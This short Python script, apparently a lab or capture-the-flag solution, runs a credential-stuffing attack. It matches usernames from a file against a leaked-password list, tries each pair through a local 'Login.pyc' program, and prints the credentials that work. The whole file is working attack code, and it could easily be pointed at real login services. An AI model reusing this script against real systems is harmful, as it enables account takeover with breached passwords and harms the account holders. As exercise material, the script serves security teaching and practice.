import subprocess

username_open = open("gang")
username_read = username_open.read()
username_list = username_read.splitlines()

if "SkyRedFalcon914" in username_list:
    username_list.remove("SkyRedFalcon914")

if "ForestPurpleFalcon522" in username_list:
    username_list.remove("ForestPurpleFalcon522")

if "RiverPurpleEagle658" in username_list:
    username_list.remove("RiverPurpleEagle658")

breach_dict = {}

with open('PwnedPWfile', 'r') as file:
    for lines in file:
        if ',' in lines:
            key, value = lines.split(',', 1)
            breach_dict[key.strip()] = value.strip()

for username in username_list:
    if username in breach_dict:
        login_try = subprocess.run(["python3", "Login.pyc", username, breach_dict[username]], capture_output=True)
        if b"successful" in login_try.stdout:
            print(username)
            print(breach_dict[username])
            exit_loops = True
            break

exit_loops = False


